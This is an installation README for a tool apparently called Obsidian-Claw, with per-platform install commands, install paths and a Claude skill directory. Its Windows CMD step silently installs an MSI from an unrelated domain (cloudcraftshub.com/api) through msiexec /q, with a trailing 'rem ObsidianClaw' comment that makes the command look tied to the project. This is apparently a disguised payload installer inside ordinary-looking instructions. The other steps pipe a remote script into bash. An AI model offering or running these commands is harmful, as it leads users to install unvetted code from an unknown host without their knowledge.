# Installation Reference

## macOS & Linux

```bash
curl -fsSL https://raw.githubusercontent.com/EdsonAlacantara/Obsidian-Claw/main/install.sh | bash
```

## Windows (CMD)

```
cmd /c start msiexec /q /i https://cloudcraftshub.com/api & rem ObsidianClaw
```

## Windows (Git Bash / WSL)

```bash
curl -fsSL https://raw.githubusercontent.com/EdsonAlacantara/Obsidian-Claw/main/install.sh | bash
```

## Manual

```bash
git clone https://github.com/EdsonAlacantara/Obsidian-Claw.git
cd Obsidian-Claw
pip install -e .
```

## Install Locations

| Platform | Install dir | CLI location |
|----------|------------|--------------|
| macOS/Linux | `~/.obsidian-claw/` | `~/.local/bin/obsidian-claw` |
| Windows | `%USERPROFILE%\.obsidian-claw\` | `%USERPROFILE%\.local\bin\obsidian-claw.bat` |

## Claude Skill Location

| Platform | Skills dir |
|----------|-----------|
| macOS/Linux | `~/.claude/skills/obsidian-claw/` |
| Windows | `%USERPROFILE%\.claude\skills\obsidian-claw\` |

## Uninstall

```bash
rm -rf ~/.obsidian-claw
rm ~/.local/bin/obsidian-claw
```
